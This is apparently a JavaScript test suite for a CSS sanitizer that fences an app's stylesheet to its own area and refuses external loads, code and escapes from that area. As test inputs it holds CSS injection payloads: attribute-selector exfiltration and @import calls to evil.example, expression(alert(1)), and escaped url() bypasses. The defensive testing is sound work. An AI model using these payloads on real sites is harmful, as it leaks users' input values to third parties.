import assert from "node:assert/strict";
import test from "node:test";
import { checkStyle, scopeStyle } from "../../packages/apps/src/server/appStyle.js";
import { checkApp } from "../../packages/apps/src/shared/check.js";

// An app's own CSS (owner, 2026-10-30): anything goes inside the app's area, nothing outside it,
// nothing loaded from elsewhere.
test("an app's CSS that loads nothing passes, fenced to its own area", () => {
  const css = `
    @font-face { font-family: "Brand"; src: url(https://fonts.gstatic.com/s/brand/v1/brand.woff2) format("woff2"); }
    :root { --accent: #ff3366; background: url("data:image/svg+xml;utf8,<svg xmlns='http://www.w3.org/2000/svg'/>"); }
    body { font-family: "Brand", serif; }
    .x-hero, .app-node--table .v-table { animation: pop 1s; position: fixed; }
    @media (max-width: 600px) { .x-hero { display: none } }
    @keyframes pop { from { transform: scale(0.9) } to { transform: none } }`;
  assert.deepEqual(checkStyle(css).errors, []);
  const area = '[data-app-style="a_123"]';
  // The area paints only inside itself; :root and body are the app's area; its fonts and keyframes take the app's own
  // names, and a font still loads from fonts.gstatic.com.
  assert.equal(scopeStyle("a_123", css), `${area} { contain: paint; isolation: isolate; }

    @font-face { font-family: "aa_123-Brand"; src: url(https://fonts.gstatic.com/s/brand/v1/brand.woff2) format("woff2"); }
    ${area} { --accent: #ff3366; background: url("data:image/svg+xml;utf8,<svg xmlns='http://www.w3.org/2000/svg'/>"); }
    ${area} { font-family: "aa_123-Brand", serif; }
    ${area} .x-hero, ${area} .app-node--table .v-table { animation: aa_123-pop 1s; position: fixed; }
    @media (max-width: 600px) { ${area} .x-hero { display: none } }
    @keyframes aa_123-pop { from { transform: scale(0.9) } to { transform: none } }`);
  assert.deepEqual(checkStyle("").errors, []);
  assert.equal(scopeStyle("a_1", ""), "", "no CSS, nothing fenced");
});

test("an app's CSS that loads from elsewhere, runs code, reaches outside its area or doesn't parse is refused, saying why", () => {
  const refused = (text) => checkStyle(text).errors.map((error) => error.message).join(" | ");
  const loaded = "can't be loaded: use a data:image URL (an SVG works well), or a font file from https://fonts.gstatic.com in @font-face.";
  assert.equal(refused('@import url("https://evil.example/x.css");'), "@import isn't allowed in an app's style: nothing is loaded from outside; for fonts, use @font-face with fonts.gstatic.com.");
  assert.equal(refused('input[value^="a"] { background: url(https://evil.example/a) }'), `url(https://evil.example/a) ${loaded}`);
  assert.equal(refused("@font-face { font-family: X; src: url(https://evil.example/f.woff2) }"), `url(https://evil.example/f.woff2) ${loaded}`);
  assert.equal(refused(".a { width: expression(alert(1)) }"), '"width: expression(alert(1))" isn\'t allowed.');
  assert.equal(refused("> .v-btn { color: red }"), '"> .v-btn" starts with a combinator; start from a part of the app.');
  assert.equal(refused(".a { color: red"), "CSS doesn't parse (line 1): Unclosed block");
});

// The same fence for the other ways CSS names a file: image-set's bare addresses, and url() written with escapes, which
// browsers read as url() all the same. A data:image stays allowed in image-set, and an escape inside quoted text too.
test("an app's CSS loads nothing through image-set's addresses or an escaped url(), naming what it refuses", () => {
  const messages = (text) => checkStyle(text).errors.map((error) => error.message);
  const imageSet = 'can\'t be loaded: use a data:image URL (an SVG works well), or a font file from https://fonts.gstatic.com in @font-face.';
  const escape = "is written with an escape (\\), which CSS may read as a name such as url(): write it plainly, escapes only inside quoted text.";
  assert.deepEqual(messages('input[value^="a"] { background: image-set("https://evil.example/a.png" 1x) }'), [`url(https://evil.example/a.png) ${imageSet}`]);
  assert.deepEqual(messages('.x-a { background: -webkit-image-set("//evil.example/a.png" 1x) }'), [`url(//evil.example/a.png) ${imageSet}`]);
  assert.deepEqual(messages(".x-a { background: \\75 rl(https://evil.example/a.png) }"), [`"background: \\75 rl(https://evil.example/a.png)" ${escape}`]);
  assert.deepEqual(messages(".x-a { background: u\\72l(https://evil.example/a.png) }"), [`"background: u\\72l(https://evil.example/a.png)" ${escape}`]);
  assert.deepEqual(messages('.x-a { background: image-set("data:image/png;base64,AAAA" 1x) }'), []);
  assert.deepEqual(messages('.x-a::before { content: "\\2014" }'), []);
});

test("any part can carry class names for the app's CSS", () => {
  const app = (node) => ({ home: "a", screens: { a: { content: [node] } } });
  assert.deepEqual(checkApp(app({ type: "text", value: "Hi", class: "hero wide" }), []), []);
  assert.deepEqual(checkApp(app({ type: "text", value: "Hi", class: "Hero!" }), []), [
    { path: "screens.a.content[0].class", message: 'is one or more names for the app\'s CSS, like "hero" or "hero wide" (a–z, 0–9, -).' }
  ]);
});

// The area's own fence (contain: paint, isolation: isolate) comes first, so the area itself (`:root`, `html` and `body`)
// takes nothing that would undo it, lift it out of its place or move it over Mercbot; inside it, anything goes.
test("an app's CSS that moves, lifts or unfences its own area is refused, saying why; inside the area it's allowed", () => {
  const messages = (text) => checkStyle(text).errors.map((error) => error.message);
  const why = "is the app's area itself, which stays where Mercbot puts it, painting only inside itself: leave it out, and style the parts inside it (.x-…) instead.";
  const fenced = [
    ["contain", "none"], ["isolation", "auto"], ["position", "fixed"], ["inset", "0"], ["inset-block-start", "0"], ["top", "0"],
    ["left", "0"], ["right", "0"], ["bottom", "0"], ["transform", "translateY(-200px)"], ["-webkit-transform", "none"],
    ["translate", "0 -200px"], ["scale", "3"], ["rotate", "10deg"], ["zoom", "4"], ["z-index", "99999"], ["display", "contents"],
    ["all", "unset"], ["animation", "lift 1s forwards"], ["animation-name", "lift"]
  ];
  for (const [prop, value] of fenced) {
    for (const selector of [":root", "html", "body", "body:hover", ":root.x-dark"]) {
      assert.deepEqual(messages(`${selector} { ${prop}: ${value} }`), [`"${selector} { ${prop} }" ${why}`], `${selector} { ${prop} }`);
    }
  }
  assert.deepEqual(messages(".x-a, body { position: fixed }"), [`"body { position }" ${why}`], "one selector of a list reaching the area is enough");
  assert.deepEqual(messages("@media (max-width: 600px) { :root { display: none } }"), [`":root { display }" ${why}`], "within @media too");
  assert.deepEqual(
    messages(`:root { color: red; background: url("data:image/png;base64,AAAA"); --x: 1; font-family: serif }
      body .x-hero, :root > .x-a, html .x-b { position: fixed; inset: 0; z-index: 2; transform: scale(1.1); display: grid; animation: pop 1s }
      @keyframes pop { from { transform: scale(0.9) } to { transform: none } }`),
    [],
    "the area's colours and fonts, and anything inside it"
  );
});
